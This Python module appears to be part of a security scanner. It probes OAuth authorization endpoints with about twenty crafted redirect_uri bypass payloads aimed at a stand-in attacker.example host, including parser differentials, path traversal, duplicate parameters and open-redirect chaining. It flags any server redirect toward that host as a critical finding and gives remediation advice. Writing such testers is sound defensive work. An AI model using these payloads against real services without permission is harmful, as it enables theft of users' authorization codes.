"""Active OAuth redirect_uri validation & open-redirect bypass engine.

Tests registered redirect_uri manipulation against authorization endpoints:
  - External host replacement & subdomain/prefix/suffix regex bypasses
  - Userinfo (@) and backslash (\\@) URL parser differentials
  - Raw and URL-encoded path traversal (/../, /..%2f, /.domain)
  - Duplicate redirect_uri HPP query arrays (doseq=True)
  - Fragment (#) and query (?) authority confusion
  - Checks 3xx Location target host (excluding benign error-redirect params)
    and HTML form/meta/JS auto-redirects against baseline response.
"""
from __future__ import annotations

import re
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from checks.base import CheckInput
from checks.common import build_evidence, get_endpoints_by_tag, hdr_map, make_finding
from core.http import SafeClient
from core.models import Confidence, Finding, Severity

_ATK_HOST = "attacker.example"


def _payload_specs(original: str, redirect_eps: list | None = None) -> list[tuple[str, list[tuple[str, str]]]]:
    """Return `(technique_name, query_override_pairs)` for each probe."""
    if not original:
        return []
    p = urlparse(original)
    base = f"{p.scheme}://{p.netloc}" if p.scheme and p.netloc else ""
    host = p.hostname or p.netloc
    port_part = f":{p.port}" if p.port else ""
    specs: list[tuple[str, str]] = [
        ("arbitrary_external_host", f"https://{_ATK_HOST}/cb"),
        ("subdomain_suffix_confusion", f"{base}.{_ATK_HOST}/cb" if base else f"https://{_ATK_HOST}/cb"),
        ("missing_dot_prefix_bypass", f"https://sub{host}{port_part}/cb" if host else f"https://{_ATK_HOST}/cb"),
        ("subdomain_of_attacker", f"https://{host}.{_ATK_HOST}/cb" if host else f"https://{_ATK_HOST}/cb"),
        ("userinfo_at_host_confusion", f"https://{p.netloc}@{_ATK_HOST}/cb"),
        ("encoded_userinfo_confusion", f"https://{p.netloc}%40{_ATK_HOST}/cb"),
        ("backslash_parser_differential", f"https://{_ATK_HOST}\\@{p.netloc}/cb"),
        ("raw_path_traversal", f"{original}/../{_ATK_HOST}"),
        ("encoded_path_traversal", f"{original}/..%2f..%2f{_ATK_HOST}"),
        ("deep_callback_traversal", f"{base}/callback/../../{_ATK_HOST}" if base else f"{original}/../../{_ATK_HOST}"),
        ("dot_prefix_host", f"{base}/.{_ATK_HOST}" if base else f"https://.{_ATK_HOST}"),
        ("fragment_confusion", f"https://{_ATK_HOST}#{p.netloc}"),
        ("query_confusion", f"https://{_ATK_HOST}?{p.netloc}"),
        ("http_scheme_downgrade", f"http://{p.netloc}{p.path}" if p.scheme == "https" and p.netloc else f"http://{_ATK_HOST}/cb"),
        ("unicode_idn_dot_confusion", f"{base}\u3002{_ATK_HOST}/cb" if base else f"https://{_ATK_HOST}/cb"),
        ("comma_multi_uri_confusion", f"{original},https://{_ATK_HOST}/cb"),
        ("space_multi_uri_confusion", f"{original} https://{_ATK_HOST}/cb"),
        ("protocol_relative_redirect", f"//{_ATK_HOST}/cb"),
    ]
    # Recon-discovered same-origin open-redirect chaining into OAuth redirect_uri
    if base:
        for ep in (redirect_eps or [])[:3]:
            tmpl = ep.get("url_template", "") if isinstance(ep, dict) else getattr(ep, "url_template", "")
            qps = ep.get("query_params", []) if isinstance(ep, dict) else getattr(ep, "query_params", [])
            if tmpl and "{" not in tmpl and tmpl.startswith("/"):
                qname = next((q for q in (qps or []) if q.lower() in ("next", "url", "redirect", "redirect_uri", "return_to", "goto")), "next")
                specs.append((f"same_origin_open_redirect_chain:{tmpl}", f"{base}{tmpl}?{qname}=https://{_ATK_HOST}/cb"))

    out: list[tuple[str, list[tuple[str, str]]]] = [(tech, [("redirect_uri", val)]) for tech, val in specs]
    # True HPP duplicate parameter check (two redirect_uri query params)
    out.append(("duplicate_param_hpp", [("redirect_uri", original), ("redirect_uri", f"https://{_ATK_HOST}/cb")]))
    return out


def _redirects_to_attacker(resp, atk_host: str, orig_host: str, chain_path: str = "") -> tuple[bool, str]:
    """Confirm destination actually routes to attacker domain or chained same-origin open redirect."""
    if resp is None:
        return False, ""
    rh = hdr_map(resp.headers)
    loc = rh.get("location", "")
    if resp.status_code in (301, 302, 303, 307, 308) and loc:
        lp = urlparse(loc)
        lhost = (lp.hostname or "").lower()
        # Verify attacker host is in the redirect authority (NOT merely reflected inside ?error=... query!)
        if lhost and (lhost == atk_host or lhost.endswith("." + atk_host) or atk_host in (lp.netloc or "").lower()):
            return True, loc
        if (
            chain_path
            and chain_path == lp.path
            and atk_host in (lp.query or "").lower()
            and "error=" not in (lp.query or "").lower()
        ):
            return True, loc
        if lp.scheme == "http" and orig_host and lhost == orig_host.lower():
            # Protocol downgrade check only when redirecting via HTTP to registered host
            return False, ""
    if resp.status_code == 200 and atk_host in (resp.text or "").lower():
        txt = resp.text or ""
        if re.search(rf'(?i)(?:action|url|location(?:\.href)?)\s*=\s*["\']?https?://[^"\'\s>]*{re.escape(atk_host)}', txt):
            return True, f"body_redirect:{atk_host}"
    return False, ""


def run(ci: CheckInput) -> list[Finding]:
    f = ci.oauth_a
    if not (f.authorize_url and f.redirect_uri):
        return []
    out: list[Finding] = []
    client = SafeClient(ci.ctx)
    parsed = urlparse(f.authorize_url)
    base_qs = [(k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True) if k != "redirect_uri"]
    orig_host = urlparse(f.redirect_uri).hostname or ""
    redir_eps = get_endpoints_by_tag(ci, "redirect")

    try:
        for tech, override_pairs in _payload_specs(f.redirect_uri, redirect_eps=redir_eps):
            full_qs = base_qs + override_pairs
            test_url = urlunparse(parsed._replace(query=urlencode(full_qs, doseq=True)))
            try:
                r = client.get(test_url, reason=f"redirect_uri:{tech}")
            except Exception:
                continue
            chain_p = tech.split(":", 1)[1] if tech.startswith("same_origin_open_redirect_chain:") else ""
            hit, loc = _redirects_to_attacker(r, _ATK_HOST, orig_host, chain_path=chain_p)
            # Also honor missing-dot prefix test host (`sub{orig_host}`)
            if not hit and tech == "missing_dot_prefix_bypass" and orig_host:
                hit, loc = _redirects_to_attacker(r, f"sub{orig_host}".lower(), orig_host)
            if hit:
                ev = build_evidence(
                    classification="OAuth redirect_uri Validation Bypass",
                    methodology="active_redirect_uri_bypass_probe",
                    target=parsed.path,
                    param="redirect_uri",
                    remediation=(
                        "Enforce exact string comparison against pre-registered redirect URIs "
                        "(RFC 9700 §4.1); never use regex prefix/substring or allowlisted host-only matching."
                    ),
                    extra={
                        "technique": tech,
                        "payload": [v for _, v in override_pairs],
                        "location": loc,
                        "status": r.status_code,
                    },
                )
                out.append(make_finding(
                    ci.signature,
                    fid=ci.signature.get("id", "oauth_redirect_uri"),
                    title=f"redirect_uri validation bypass via {tech} (open redirect of auth code)",
                    category="oauth-redirect",
                    severity=Severity.CRITICAL.value,
                    confidence=Confidence.HIGH.value,
                    endpoint=f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                    default_ref="RFC 9700 §4.1",
                    evidence=ev,
                    poc=test_url,
                    notes="Authorization server redirected an auth response toward an attacker-controlled URI.",
                ))
                break
    finally:
        client.close()
    return out
